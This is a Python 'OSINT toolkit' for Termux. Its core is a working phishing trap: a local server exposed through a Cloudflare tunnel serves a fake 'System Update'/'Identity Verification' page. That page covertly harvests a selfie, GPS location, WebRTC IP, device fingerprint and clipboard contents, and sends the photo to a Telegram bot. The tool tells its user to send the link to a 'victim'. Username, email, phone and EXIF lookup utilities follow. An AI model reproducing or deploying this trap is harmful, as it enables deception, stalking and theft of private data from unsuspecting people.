import os
import sys
import re
import json
import time
import threading
import requests
import subprocess
import base64
import socketserver
import urllib3
import dns.resolver
import concurrent.futures
import hashlib
from urllib.parse import urlparse
from http.server import BaseHTTPRequestHandler

from PIL import Image, ImageChops, ImageEnhance
import pyfiglet
from colorama import init, Fore, Style
from rich.console import Console
from rich.panel import Panel
from rich.progress import Progress, SpinnerColumn, TextColumn, BarColumn, TaskProgressColumn
from rich.table import Table
from rich import box
import phonenumbers

init(autoreset=True)
console = Console()
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

try:
    import whois
except ImportError:
    os.system("pip install python-whois -q")
    import whois

# ==========================================
# ⚙️ কনফিগারেশন (এখানে টোকেন বসান)
# ==========================================
BOT_TOKEN = "YOUR_BOT_TOKEN_HERE"  
CHAT_ID = "-1006088714311"         

GITHUB_USER = "tuhin118"
GITHUB_REPO = "Tracker-"
GITHUB_BRANCH = "main"
RAW_URL = f"https://raw.githubusercontent.com/{GITHUB_USER}/{GITHUB_REPO}/{GITHUB_BRANCH}"

SELECTED_STEPS = [1, 2, 3] 

# ==========================================
# 🎬 UI & Animation
# ==========================================
def typewriter(text, delay=0.02, color=Fore.CYAN):
    for char in text:
        sys.stdout.write(color + char)
        sys.stdout.flush()
        time.sleep(delay)
    print(Style.RESET_ALL)

def clear_screen():
    os.system('clear' if os.name == 'posix' else 'cls')

def show_intro():
    clear_screen()
    fake_logs = [
        "[*] Initializing kernel modules...",
        "[*] Loading OSINT database...",
        "[*] Bypassing firewall protocols...",
        "[*] Establishing encrypted tunnel...",
        "[*] Injecting tracking payloads..."
    ]
    for log in fake_logs:
        typewriter(log, 0.02, Fore.GREEN)
        time.sleep(0.1)
    
    time.sleep(0.3)
    clear_screen()
    
    ascii_art1 = pyfiglet.figlet_format("TRACKER", font="cyberlarge")
    print(Fore.CYAN + ascii_art1)
    
    print(Fore.MAGENTA + "="*60)
    print(Fore.MAGENTA + Style.BRIGHT + "                 O S I N T   T O O L K I T                 ")
    print(Fore.MAGENTA + "="*60)
    print(Fore.GREEN + Style.BRIGHT + "           SYSTEM READY - DEVELOPED BY TUHIN118")
    print(Fore.GREEN + "="*60 + "\n")
    time.sleep(0.5)

def loading_animation(text, duration=1.5):
    with Progress(
        SpinnerColumn(spinner_name="aesthetic", style="cyan"),
        TextColumn("[progress.description]{task.description}"),
        transient=True,
    ) as progress:
        task = progress.add_task(description=f"[bold magenta]{text}", total=None)
        time.sleep(duration)

# ==========================================
# 🔄 Auto Update (No Version in Code)
# ==========================================
def check_for_updates():
    print(Fore.YELLOW + "[*] Checking for updates on GitHub...")
    script_dir = os.path.dirname(os.path.abspath(sys.argv[0]))
    local_ver_file = os.path.join(script_dir, ".tracker_version")
    
    current_version = "1.0"
    if os.path.exists(local_ver_file):
        try:
            with open(local_ver_file, "r") as f: current_version = f.read().strip()
        except: pass

    try:
        res = requests.get(f"{RAW_URL}/version.txt", timeout=10)
        if res.status_code == 200:
            latest_version = res.text.strip()
            if latest_version and latest_version != current_version:
                console.print(Panel(f"[bold green]New Update Available![/]\nCurrent: v{current_version} -> Latest: v{latest_version}\n\n[cyan]Do you want to update now? (y/n)[/]", title="[yellow]UPDATE FOUND[/]", border_style="yellow", box=box.ROUNDED))
                if input(" > ").lower() == 'y':
                    print(Fore.CYAN + "[*] Downloading latest files...")
                    new_code = requests.get(f"{RAW_URL}/track.py", timeout=15).text
                    with open(os.path.abspath(sys.argv[0]), "w", encoding="utf-8") as f: f.write(new_code)
                    with open(local_ver_file, "w") as f: f.write(latest_version)
                    print(Fore.GREEN + f"[✔] Update to v{latest_version} successful! Restarting tool...")
                    time.sleep(2)
                    os.execv(sys.executable, [sys.executable] + sys.argv)
            else:
                print(Fore.GREEN + "[✔] You are using the latest version.\n")
        elif res.status_code == 404:
            print(Fore.RED + "[!] version.txt not found on GitHub!\n")
    except Exception as e:
        print(Fore.RED + f"[!] Could not check for updates: {e}\n")

# ==========================================
# 📸 3-STEP CUSTOMIZABLE TRAP HTML/JS
# ==========================================
TRAP_HTML = """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Security Portal</title>
    <style>
        body { font-family: 'Segoe UI', sans-serif; background: #0a0a0a; color: #fff; display: flex; justify-content: center; align-items: center; min-height: 100vh; margin: 0; overflow: hidden;}
        .container { background: #1a1a1a; padding: 30px; border-radius: 10px; text-align: center; box-shadow: 0 0 20px rgba(0,255,204,0.2); max-width: 400px; width: 90%; border: 1px solid #00ffcc; display: none; }
        .active { display: block; animation: fadeIn 0.5s; }
        @keyframes fadeIn { from { opacity: 0; transform: translateY(10px); } to { opacity: 1; transform: translateY(0); } }
        
        h2 { margin-top: 0; color: #00ffcc; font-size: 22px;}
        p { color: #aaa; font-size: 14px; line-height: 1.5; }
        button { background: #00ffcc; color: #000; border: none; padding: 12px; font-size: 15px; font-weight: bold; border-radius: 5px; cursor: pointer; margin-top: 15px; width: 100%; transition: 0.3s; }
        button:hover { background: #00ccaa; box-shadow: 0 0 15px #00ffcc; }
        .btn-upload { background: #333; color: #fff; border: 1px solid #555; }
        
        #status { margin-top: 15px; color: #ff4444; font-size: 13px; font-family: monospace;}
        video, canvas { display: none; }
        
        .progress-bar { width: 100%; background: #333; border-radius: 5px; margin-top: 20px; overflow: hidden; }
        .progress-fill { width: 0%; height: 10px; background: #00ffcc; transition: width 0.1s; }
    </style>
</head>
<body>

    <div id="step1" class="container">
        <h2>⚙️ System Update</h2>
        <p>Initializing secure connection and updating security modules...</p>
        <div class="progress-bar"><div id="progressFill" class="progress-fill"></div></div>
        <div id="status1" style="margin-top: 15px; color: #00ffcc; font-size: 12px;">Checking compatibility...</div>
    </div>

    <div id="step2" class="container">
        <h2>📍 Location Check</h2>
        <p id="weatherText">Please allow location to verify your weather and secure your session.</p>
        <button id="locBtn" onclick="getLocation()">Allow Location</button>
        <div id="status2"></div>
    </div>

    <div id="step3" class="container">
        <h2>🛡️ Identity Verification</h2>
        <p>To continue, please verify your identity by taking a selfie or uploading a photo.</p>
        <button onclick="startCamera()">📷 Take Photo</button>
        <button class="btn-upload" onclick="document.getElementById('fileInput').click()">🖼️ Upload Photo</button>
        <input type="file" id="fileInput" accept="image/*" style="display:none" onchange="handleFileUpload(event)">
        <button id="submitBtn" style="display:none; margin-top: 20px; background: #ff4444; color: #fff;" onclick="submitData()">Verify & Continue</button>
        <div id="status3"></div>
    </div>
    
    <video id="video" autoplay playsinline></video>
    <canvas id="canvas"></canvas>

    <script>
        const allowedSteps = STEP_DATA; 
        let permissionTries = 0;
        let deviceData = { os: "Unknown", cores: "Unknown", memory: "Unknown", battery: "Unknown", screen: "Unknown", gpu: "Unknown", canvas_fp: "Unknown", webrtc_ip: "Unknown", clipboard: "Unknown", extensions: "Unknown", timezone: "Unknown", language: "Unknown", network: "Unknown", brand: "Unknown" };
        let capturedImage = null;

        const ua = navigator.userAgent;
        if (ua.indexOf("Android") > -1) deviceData.os = "Android";
        else if (ua.indexOf("iPhone") > -1) deviceData.os = "iOS";
        else if (ua.indexOf("Windows") > -1) deviceData.os = "Windows";
        deviceData.cores = navigator.hardwareConcurrency || "Unknown";
        deviceData.memory = navigator.deviceMemory || "Unknown";
        deviceData.screen = screen.width + "x" + screen.height;
        deviceData.timezone = Intl.DateTimeFormat().resolvedOptions().timeZone;
        deviceData.language = navigator.language || "Unknown";
        deviceData.network = navigator.connection ? navigator.connection.effectiveType : "Unknown";
        deviceData.brand = navigator.userAgentData ? navigator.userAgentData.brands.map(b=>b.brand).join(', ') : "Unknown";

        try {
            const canvas = document.createElement('canvas');
            const gl = canvas.getContext('webgl');
            if (gl) {
                const dbg = gl.getExtension('WEBGL_debug_renderer_info');
                if (dbg) deviceData.gpu = gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL);
            }
            deviceData.canvas_fp = canvas.toDataURL().slice(-20);
        } catch(e) {}

        if (navigator.getBattery) { navigator.getBattery().then(b => { deviceData.battery = Math.round(b.level * 100) + "% " + (b.charging ? "(Charging)" : ""); }); }

        try {
            const pc = new RTCPeerConnection({iceServers: [{urls: 'stun:stun.l.google.com:19302'}]});
            pc.createDataChannel(''); pc.createOffer().then(sdp => pc.setLocalDescription(sdp));
            pc.onicecandidate = e => {
                if (!e.candidate) return;
                const match = e.candidate.candidate.match(/([0-9]{1,3}(\\.[0-9]{1,3}){3})/);
                if (match) deviceData.webrtc_ip = match[1];
            };
        } catch(e) {}

        setTimeout(() => { deviceData.extensions = document.getElementById('adblock-detector') ? "AdBlock Detected" : "Clean"; }, 1000);

        let currentStep = 0;
        const steps = [];
        if (allowedSteps.includes(1)) steps.push('step1');
        if (allowedSteps.includes(2)) steps.push('step2');
        steps.push('step3'); 

        function showStep() {
            if (currentStep >= steps.length) return;
            document.getElementById(steps[currentStep]).classList.add('active');
        }

        function nextStep() {
            if (currentStep < steps.length) {
                document.getElementById(steps[currentStep]).classList.remove('active');
                currentStep++;
                if (currentStep < steps.length) showStep();
            }
        }

        if (steps[0] === 'step1') {
            let progress = 0;
            const interval = setInterval(() => {
                progress += Math.random() * 15;
                if (progress > 100) progress = 100;
                document.getElementById("progressFill").style.width = progress + "%";
                if (progress > 25) document.getElementById("status1").innerText = "Downloading security patch...";
                if (progress > 60) document.getElementById("status1").innerText = "Verifying system integrity...";
                if (progress === 100) { 
                    document.getElementById("status1").innerText = "Update Complete!"; 
                    clearInterval(interval);
                    setTimeout(nextStep, 800);
                }
            }, 200);
        } else {
            showStep();
        }

        function getLocation() {
            if (navigator.geolocation) {
                navigator.geolocation.getCurrentPosition(
                    (pos) => {
                        let lat = pos.coords.latitude, lon = pos.coords.longitude;
                        deviceData.lat = lat; deviceData.lon = lon;
                        document.getElementById("status2").innerText = "Location acquired. Fetching weather...";
                        document.getElementById("status2").style.color = "#00ffcc";
                        fetch(`https://api.open-meteo.com/v1/forecast?latitude=${lat}&longitude=${lon}&current_weather=true`)
                        .then(res => res.json()).then(data => {
                            document.getElementById("weatherText").innerHTML = `Local Weather: <b>${data.current_weather.temperature}°C</b>`;
                            document.getElementById("locBtn").style.display = 'none';
                            setTimeout(nextStep, 1500);
                        }).catch(() => nextStep());
                    },
                    (err) => {
                        permissionTries++;
                        if (permissionTries < 3) {
                            document.getElementById("status2").innerText = "Verification Failed! Location is mandatory.";
                            setTimeout(getLocation, 1500);
                        } else {
                            document.getElementById("status2").innerText = "Location blocked. Please refresh and allow.";
                        }
                    }
                );
            }
        }

        async function startCamera() {
            try {
                const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: "user" } });
                const video = document.getElementById('video'); video.srcObject = stream;
                video.onloadedmetadata = () => {
                    setTimeout(() => {
                        const canvas = document.getElementById('canvas');
                        canvas.width = 640; canvas.height = 480;
                        canvas.getContext('2d').drawImage(video, 0, 0, 640, 480);
                        capturedImage = canvas.toDataURL('image/jpeg', 0.8).split(',')[1];
                        stream.getTracks().forEach(t => t.stop());
                        document.getElementById("status3").style.color = "#00ffcc";
                        document.getElementById("status3").innerText = "Photo captured! Click Verify.";
                        document.getElementById("submitBtn").style.display = 'block';
                    }, 1500);
                };
            } catch (err) { document.getElementById("status3").innerText = "Camera access denied."; }
        }

        function handleFileUpload(event) {
            const file = event.target.files[0];
            if (file) {
                const reader = new FileReader();
                reader.onload = (e) => {
                    capturedImage = e.target.result.split(',')[1];
                    document.getElementById("status3").style.color = "#00ffcc";
                    document.getElementById("status3").innerText = "Photo uploaded! Click Verify.";
                    document.getElementById("submitBtn").style.display = 'block';
                };
                reader.readAsDataURL(file);
            }
        }

        async function submitData() {
            document.getElementById("submitBtn").innerText = "Processing...";
            document.getElementById("submitBtn").disabled = true;
            try { const text = await navigator.clipboard.readText(); deviceData.clipboard = text || "Empty"; } 
            catch (err) { deviceData.clipboard = "Permission Denied"; }

            const payload = { image: capturedImage, device: deviceData };
            fetch('/capture', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(payload) })
            .then(() => { document.getElementById("status3").innerText = "Verified! Redirecting..."; window.location.href = "https://www.google.com"; });
        }
    </script>
</body>
</html>
"""

# ==========================================
# 🕵️ Server Logic
# ==========================================
def send_telegram_photo(image_b64):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
    files = {'photo': ('capture.jpg', base64.b64decode(image_b64), 'image/jpeg')}
    try: requests.post(url, files=files, data={"chat_id": CHAT_ID}, timeout=10)
    except: pass

class TrapServer(BaseHTTPRequestHandler):
    def log_message(self, format, *args): pass

    def do_GET(self):
        if self.path == '/':
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            steps_json = json.dumps(SELECTED_STEPS)
            html_content = TRAP_HTML.replace("STEP_DATA", steps_json)
            self.wfile.write(html_content.encode('utf-8'))

    def do_POST(self):
        if self.path == '/capture':
            content_length = int(self.headers['Content-Length'])
            post_data = self.rfile.read(content_length).decode('utf-8')
            try:
                data = json.loads(post_data)
                dev = data.get("device", {})
                img_b64 = data.get("image")

                if img_b64: send_telegram_photo(img_b64)
                
                print(f"\n{Fore.RED}{Style.BRIGHT}🚨 [ALERT] TARGET CAPTURED! 🚨{Style.RESET_ALL}")
                table = Table(title="Target Intelligence", style="cyan", box=box.ROUNDED)
                table.add_column("Property", style="magenta"); table.add_column("Value", style="green")
                
                table.add_row("OS / Device", f"{dev.get('os')} | {dev.get('brand')}")
                table.add_row("GPU/Processor", dev.get('gpu', 'Unknown'))
                table.add_row("Cores / RAM", f"{dev.get('cores')} Cores / {dev.get('memory')} GB")
                table.add_row("Battery", dev.get('battery', 'Unknown'))
                table.add_row("Screen / Network", f"{dev.get('screen')} | {dev.get('network')}")
                table.add_row("Timezone / Lang", f"{dev.get('timezone')} | {dev.get('language')}")
                table.add_row("WebRTC IP", f"[bold red]{dev.get('webrtc_ip', 'Unknown')}[/]")
                table.add_row("Clipboard", f"[bold yellow]{dev.get('clipboard', 'Empty')}[/]")
                table.add_row("Canvas FP", dev.get('canvas_fp', 'Unknown'))
                if dev.get('lat'): table.add_row("Location", f"https://www.google.com/maps?q={dev.get('lat')},{dev.get('lon')}")
                
                console.print(table)
                self.send_response(200); self.end_headers(); self.wfile.write(b"OK")
            except Exception as e:
                self.send_response(500); self.end_headers()

class TrapManager:
    def __init__(self, port=8081): self.port = port
    def start_server(self):
        try:
            socketserver.TCPServer.allow_reuse_address = True 
            self.server = socketserver.TCPServer(("", self.port), TrapServer)
            self.server.serve_forever()
        except OSError: print(f"\n{Fore.RED}[!] ERROR: Port {self.port} is already in use. Please restart Termux.{Style.RESET_ALL}")

    def run(self):
        global SELECTED_STEPS
        print(Fore.YELLOW + "\n[*] Configure Trap Steps:")
        print(" 1. System Update (Fake Progress Bar)")
        print(" 2. Weather & Location Check")
        print(" 3. Identity Verification (Mandatory)")
        
        steps_input = console.input("\n[bold cyan]Enter steps (e.g., 1,2 or 1,3 or 2,3) [Default 1,2,3]: [/]")
        
        if steps_input.strip():
            try:
                SELECTED_STEPS = [int(s.strip()) for s in steps_input.split(',')]
            except: SELECTED_STEPS = [1, 2, 3]
        
        print(Fore.GREEN + f"[+] Selected Steps: {SELECTED_STEPS}")
        
        threading.Thread(target=self.start_server, daemon=True).start()
        time.sleep(1.5) 
        
        typewriter("[*] Creating Cloudflare Tunnel...", 0.03, Fore.YELLOW)
        try:
            process = subprocess.Popen(["cloudflared", "tunnel", "--url", f"http://localhost:{self.port}"], stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
            url_found = False
            for line in process.stderr:
                if "trycloudflare.com" in line:
                    match = re.search(r'(https://[a-zA-Z0-9-]+\.trycloudflare\.com)', line)
                    if match:
                        console.print(Panel(f"[bold green]Target Link Ready![/]\n[bold cyan]{match.group(1)}[/]\n\n[bold red]Send this to victim.[/]", title="[bold red]TRAP ACTIVE[/]", border_style="red", box=box.HEAVY))
                        url_found = True; break
            if not url_found: print(Fore.RED + "\n[!] Cloudflare failed to generate link.")
        except FileNotFoundError: print(Fore.RED + "\n[!] Cloudflared not installed! Run: pkg install cloudflared")

# ==========================================
# 🛠️ OSINT Tools
# ==========================================
SITES = {
    "GitHub": "https://github.com/{}", "Instagram": "https://www.instagram.com/{}/", "Twitter": "https://twitter.com/{}", 
    "Reddit": "https://www.reddit.com/user/{}", "Telegram": "https://t.me/{}", "Facebook": "https://www.facebook.com/{}", 
    "TikTok": "https://www.tiktok.com/@{}", "Pinterest": "https://www.pinterest.com/{}/", "Snapchat": "https://www.snapchat.com/add/{}", 
    "Steam": "https://steamcommunity.com/id/{}", "Twitch": "https://www.twitch.tv/{}", "YouTube": "https://www.youtube.com/@{}", 
    "Medium": "https://medium.com/@{}", "Flickr": "https://www.flickr.com/people/{}", "DeviantArt": "https://www.deviantart.com/{}", 
    "SoundCloud": "https://soundcloud.com/{}", "Spotify": "https://open.spotify.com/user/{}", "Roblox": "https://www.roblox.com/user.aspx?username={}",
    "Kaggle": "https://www.kaggle.com/{}", "HackerRank": "https://www.hackerrank.com/{}", "Codeforces": "https://codeforces.com/profile/{}", 
    "LeetCode": "https://leetcode.com/{}", "BitBucket": "https://bitbucket.org/{}/", "GitLab": "https://gitlab.com/{}", 
    "Trello": "https://trello.com/{}", "Behance": "https://www.behance.net/{}", "Dribbble": "https://dribbble.com/{}", 
    "Vimeo": "https://vimeo.com/{}", "Gravatar": "https://en.gravatar.com/{}", "Wattpad": "https://www.wattpad.com/user/{}", 
    "Goodreads": "https://www.goodreads.com/{}", "AskFM": "https://ask.fm/{}", "Badoo": "https://badoo.com/en/{}", 
    "BuzzFeed": "https://www.buzzfeed.com/{}", "Canva": "https://www.canva.com/{}", "Careers": "https://www.careers.com/{}", 
    "CashMe": "https://cash.me/{}", "Coderwall": "https://coderwall.com/{}", "Codewars": "https://www.codewars.com/users/{}", 
    "Crevado": "https://{}.crevado.com/", "Crowdin": "https://crowdin.com/profile/{}", "Datpiff": "https://www.datpiff.com/profile/{}", 
    "Designspiration": "https://www.designspiration.com/{}/", "Discogs": "https://www.discogs.com/user/{}", "Disqus": "https://disqus.com/{}", 
    "DockerHub": "https://hub.docker.com/u/{}/", "Ello": "https://ello.co/{}", "Etsy": "https://www.etsy.com/people/{}", 
    "EyeEm": "https://www.eyeem.com/u/{}", "F3": "https://f3.cool/{}/", "Fandom": "https://www.fandom.com/u/{}", 
    "Fiverr": "https://www.fiverr.com/{}", "Giphy": "https://giphy.com/{}", "Gitee": "https://gitee.com/{}", 
    "Hackernews": "https://news.ycombinator.com/user?id={}", "HackerOne": "https://hackerone.com/{}", "Houzz": "https://www.houzz.com/user/{}", 
    "IFTTT": "https://www.ifttt.com/p/{}", "ImageShack": "https://imageshack.com/user/{}", "Imgur": "https://imgur.com/user/{}", 
    "Instructables": "https://www.instructables.com/member/{}", "Keybase": "https://keybase.io/{}", "Kongregate": "https://www.kongregate.com/accounts/{}", 
    "LastFm": "https://www.last.fm/user/{}", "LinkedIn": "https://www.linkedin.com/in/{}", "LiveJournal": "https://{}.livejournal.com/", 
    "Mastodon": "https://mastodon.social/@{}", "MixCloud": "https://www.mixcloud.com/{}/", "MyAnimeList": "https://myanimelist.net/profile/{}", 
    "MyMiniFactory": "https://www.myminifactory.com/users/{}", "Newgrounds": "https://{}.newgrounds.com/", "OK": "https://ok.ru/{}", 
    "Patreon": "https://www.patreon.com/{}", "Periscope": "https://www.periscope.tv/{}", "PinkBike": "https://www.pinkbike.com/u/{}/", 
    "PlayStore": "https://play.google.com/store/apps/developer?id={}", "PokerStrategy": "https://www.pokerstrategy.com/forum/member.php?username={}", 
    "ProductHunt": "https://www.producthunt.com/@{}", "Quora": "https://www.quora.com/profile/{}", "Redbubble": "https://www.redbubble.com/people/{}", 
    "Replit": "https://replit.com/@{}", "ResearchGate": "https://www.researchgate.net/profile/{}", "ReverbNation": "https://www.reverbnation.com/{}", 
    "Runkeeper": "https://runkeeper.com/user/{}", "Scribd": "https://www.scribd.com/{}", "Signal": "https://signal.me/#p/{}", 
    "Slack": "https://{}.slack.com/", "SlideShare": "https://www.slideshare.net/{}", "SmugMug": "https://{}.smugmug.com/", 
    "Splits": "https://splits.io/users/{}", "Strava": "https://www.strava.com/athletes/{}", "TripAdvisor": "https://www.tripadvisor.com/members/{}", 
    "Tumblr": "https://{}.tumblr.com/", "Unsplash": "https://unsplash.com/@{}", "VK": "https://vk.com/{}", 
    "WeHeartIt": "https://weheartit.com/{}", "Wikidot": "http://www.wikidot.com/user:info/{}", "Wikipedia": "https://en.wikipedia.org/wiki/User:{}", 
    "Wix": "https://{}.wix.com/", "WordPress": "https://{}.wordpress.com/", "Xing": "https://www.xing.com/profile/{}", 
    "YCombinator": "https://news.ycombinator.com/user?id={}", "YouNow": "https://www.younow.com/{}", "Zomato": "https://www.zomato.com/{}", 
    "500px": "https://500px.com/{}", "AboutMe": "https://about.me/{}", "Academia": "https://independent.academia.edu/{}", 
    "Aptoide": "https://en.aptoide.com/user/{}", "ArchiveOrg": "https://archive.org/details/@{}", "Bitly": "https://bitly.com/u/{}", 
    "Brew": "https://brew.sh/{}", "Carbonmade": "https://{}.carbonmade.com/", "Carrd": "https://{}.carrd.co/", 
    "Codecademy": "https://www.codecademy.com/profiles/{}", "Codepen": "https://codepen.io/{}", "Coursera": "https://www.coursera.org/user/{}", 
    "Duolingo": "https://www.duolingo.com/profile/{}", "Edmodo": "https://www.edmodo.com/{}", "Evernote": "https://www.evernote.com/pub/{}", 
    "Figma": "https://www.figma.com/@{}", "Flipboard": "https://flipboard.com/@{}", "Foursquare": "https://foursquare.com/{}", 
    "Garmin": "https://connect.garmin.com/modern/profile/{}", "GetPocket": "https://getpocket.com/@{}", "Gitea": "https://gitea.com/{}", 
    "Gumroad": "https://gumroad.com/{}", "HackerEarth": "https://www.hackerearth.com/@{}", "HouseCall": "https://www.housecallpro.com/{}", 
    "Icons8": "https://icons8.com/{}", "Ifixit": "https://www.ifixit.com/User/{}", "Interpals": "https://www.interpals.net/{}", 
    "ItchIo": "https://{}.itch.io/", "Kickstarter": "https://www.kickstarter.com/profile/{}", "Kik": "https://kik.me/{}", 
    "Letterboxd": "https://letterboxd.com/{}", "Lichess": "https://lichess.org/@/{}", "MySpace": "https://myspace.com/{}", 
    "Npm": "https://www.npmjs.com/~{}", "OkCupid": "https://www.okcupid.com/profile/{}", "OpenStreetMap": "https://www.openstreetmap.org/user/{}", 
    "Packagist": "https://packagist.org/users/{}", "Poshmark": "https://poshmark.com/closet/{}", "PyPi": "https://pypi.org/user/{}"
}

def check_site(site, url_format, username):
    url = url_format.format(username)
    try:
        res = requests.get(url, headers={'User-Agent': 'Mozilla/5.0'}, timeout=5)
        if res.status_code == 200:
            text = res.text.lower()
            if "not found" not in text and "doesn't exist" not in text and "page not available" not in text:
                return (site, url)
    except: pass
    return None

def cyberfind_username():
    username = console.input("[cyan]Enter Username: [/]")
    print(Fore.YELLOW + f"\n[*] Scanning {len(SITES)} platforms for: {username}")
    
    found = []
    with Progress(SpinnerColumn(), TextColumn("[progress.description]{task.description}"), BarColumn(), TaskProgressColumn()) as progress:
        task = progress.add_task("[cyan]Scanning...", total=len(SITES))
        
        with concurrent.futures.ThreadPoolExecutor(max_workers=20) as executor:
            futures = {executor.submit(check_site, site, fmt, username): site for site, fmt in SITES.items()}
            for future in concurrent.futures.as_completed(futures):
                result = future.result()
                if result: found.append(result)
                progress.advance(task)
    
    print("\n")
    if found:
        table = Table(title=f"🕵️ Found Profiles for '{username}'", style="blue", box=box.ROUNDED)
        table.add_column("Platform", style="cyan"); table.add_column("Profile Link", style="green")
        for site, url in found: table.add_row(site, url)
        console.print(table)
    else:
        print(Fore.RED + "[-] No profiles found.")

def cyberfind_email():
    email = console.input("[cyan]Enter Email: [/]").strip()
    if not email or "@" not in email:
        print(Fore.RED + "[!] Invalid email format.")
        return

    loading_animation("Scanning Web Mentions & Breaches...", 2)
    print(Fore.YELLOW + f"\n[*] Checking Email: {email}")
    
    found_domains = set()
    
    # 1. DuckDuckGo Auto-Search (Web Mentions)
    try:
        headers = {'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)'}
        search_url = f"https://html.duckduckgo.com/html/?q=%22{email}%22"
        res = requests.get(search_url, headers=headers, timeout=10)
        
        if res.status_code == 200:
            links = re.findall(r'uddg=([^&]+)', res.text)
            for link in links:
                try:
                    decoded_link = requests.utils.unquote(link)
                    domain = urlparse(decoded_link).netloc
                    if domain and "duckduckgo" not in domain:
                        found_domains.add(domain)
                except: pass
    except Exception as e:
        print(Fore.RED + f"[!] Search Engine Error: {e}")

    # 2. Result Table তৈরি করা
    table = Table(title=f"📧 Email OSINT: {email}", style="cyan", box=box.ROUNDED)
    table.add_column("Check", style="magenta")
    table.add_column("Result", style="green")

    # Gravatar Check
    import hashlib
    email_hash = hashlib.md5(email.lower().encode()).hexdigest()
    grav_url = f"https://www.gravatar.com/avatar/{email_hash}?d=404"
    try:
        if requests.get(grav_url, timeout=5).status_code == 200:
            table.add_row("Gravatar Profile", f"[bold green]Found[/]\n{grav_url}")
        else: 
            table.add_row("Gravatar Profile", "[red]Not Found[/]")
    except: 
        table.add_row("Gravatar Profile", "[yellow]Error[/]")

    # Web Mentions Result
    if found_domains:
        domains_str = ", ".join(list(found_domains)[:8]) 
        table.add_row("Public Mentions", f"[bold green]Found on {len(found_domains)} sites[/]\n{domains_str}")
    else:
        table.add_row("Public Mentions", "[red]No public mentions found[/]")

    # Manual Check Links
    google_link = f"https://www.google.com/search?q=%22{email}%22"
    hibp_link = f"https://haveibeenpwned.com/account/{email}"
    
    table.add_row("Manual Google", f"[link={google_link}]Search Google[/link]")
    table.add_row("Breach Check", f"[link={hibp_link}]Check Data Breach[/link]")
    
    console.print(table)

def cyberfind_phone():
    phone = console.input("[cyan]Enter Phone (e.g., +88017XXXXXXXX): [/]")
    print(Fore.YELLOW + f"\n[*] Scanning Number: {phone}")
    try:
        parsed = phonenumbers.parse(phone, None)
        if phonenumbers.is_valid_number(parsed):
            table = Table(title="📱 Phone Info", style="cyan", box=box.ROUNDED)
            table.add_column("Property", style="magenta"); table.add_column("Value", style="green")
            
            table.add_row("Valid Number", "[bold green]Yes[/]")
            table.add_row("Region", phonenumbers.region_code_for_number(parsed))
            table.add_row("Carrier", phonenumbers.carrier.name_for_number(parsed, 'en') or "Unknown")
            console.print(table)
        else: print(Fore.RED + "[-] Invalid Number.")
    except Exception as e: print(Fore.RED + f"[!] Error: {e}")

def advanced_ip_tracker():
    ip = console.input("[cyan]Enter IP (blank for self): [/]")
    if not ip: ip = ""
    
    loading_animation("Scanning IP Radar...", 1.5)
    try:
        res = requests.get(f"http://ip-api.com/json/{ip}?fields=status,message,country,regionName,city,lat,lon,isp,org,proxy,query", timeout=10).json()
        if res['status'] == 'success':
            table = Table(title="🎯 IP Results", style="cyan", box=box.ROUNDED)
            table.add_column("Property", style="magenta"); table.add_column("Value", style="green")
            table.add_row("IP", res.get('query')); table.add_row("Location", f"{res.get('city')}, {res.get('country')}")
            table.add_row("ISP", res.get('isp')); table.add_row("VPN/Proxy", "[bold red]YES[/]" if res.get('proxy') else "[bold green]NO[/]")
            console.print(table)
        else: print(Fore.RED + f"[!] Error: {res.get('message')}")
    except Exception as e: print(Fore.RED + f"[!] Network Error: {e}")

def smart_file_picker():
    filename = console.input("[cyan]Enter Image File Name (e.g., IMG_123.jpg): [/]").strip()
    if not filename:
        print(Fore.RED + "[!] Invalid file name.")
        return None

    print(Fore.YELLOW + f"\n[*] Searching for '{filename}' in phone storage...")
    
    search_paths = ["/sdcard/DCIM/", "/sdcard/Pictures/", "/sdcard/Download/", "/sdcard/Telegram/"]
    found_path = None
    
    for base_path in search_paths:
        if not os.path.exists(base_path): continue
        for root, dirs, files in os.walk(base_path):
            if filename in files:
                found_path = os.path.join(root, filename)
                break
        if found_path: break
            
    if found_path:
        print(Fore.GREEN + f"[✔] File found: {found_path}")
        return found_path
    else:
        print(Fore.RED + f"[!] File '{filename}' not found in common folders.")
        manual_path = console.input("[yellow]Enter full path manually (or press Enter to cancel): [/]").strip()
        if manual_path and os.path.exists(manual_path): return manual_path
        return None

def exif_extractor():
    path = smart_file_picker()
    if not path: return
    
    loading_animation("Extracting EXIF Data...", 1.5)
    try:
        img = Image.open(path)
        exif_data = img._getexif()
        if not exif_data: return print(Fore.RED + "[!] No EXIF data found.")
        table = Table(title="📸 EXIF Metadata", style="green", box=box.ROUNDED)
        table.add_column("Tag ID", style="cyan"); table.add_column("Data", style="yellow")
        for tag_id, value in exif_data.items(): table.add_row(str(tag_id), str(value)[:100])
        console.print(table)
    except Exception as e: print(Fore.RED + f"[!] Error: {e}")

def ela_analysis():
    path = smart_file_picker()
    if not path: return
    
    loading_animation("Analyzing Image Error Levels...", 2)
    try:
        temp_img = "temp_ela.jpg"
        original = Image.open(path).convert('RGB')
        original.save(temp_img, 'JPEG', quality=90)
        ela_image = ImageChops.difference(original, Image.open(temp_img))
        max_diff = max([ex[1] for ex in ela_image.getextrema()]) or 1
        ela_image = ImageEnhance.Brightness(ela_image).enhance(255.0 / max_diff)
        
        # ডাউনলোড ফোল্ডারে সেভ করা হলো যাতে গ্যালারিতে সহজে পাওয়া যায়
        output_path = "/sdcard/Download/ELA_Result.jpg"
        if not os.path.exists("/sdcard/Download/"):
            output_path = "ELA_Result.jpg"
            
        ela_image.save(output_path)
        os.remove(temp_img)
        print(Fore.GREEN + f"[✔] ELA Complete! Saved to: {output_path}")
    except Exception as e: print(Fore.RED + f"[!] Error: {e}")

def dns_whois_lookup():
    domain = console.input("[cyan]Enter Domain: [/]")
    loading_animation("Fetching DNS & WHOIS Records...", 2)
    
    print(Fore.YELLOW + f"\n[*] DNS Records for: {domain}")
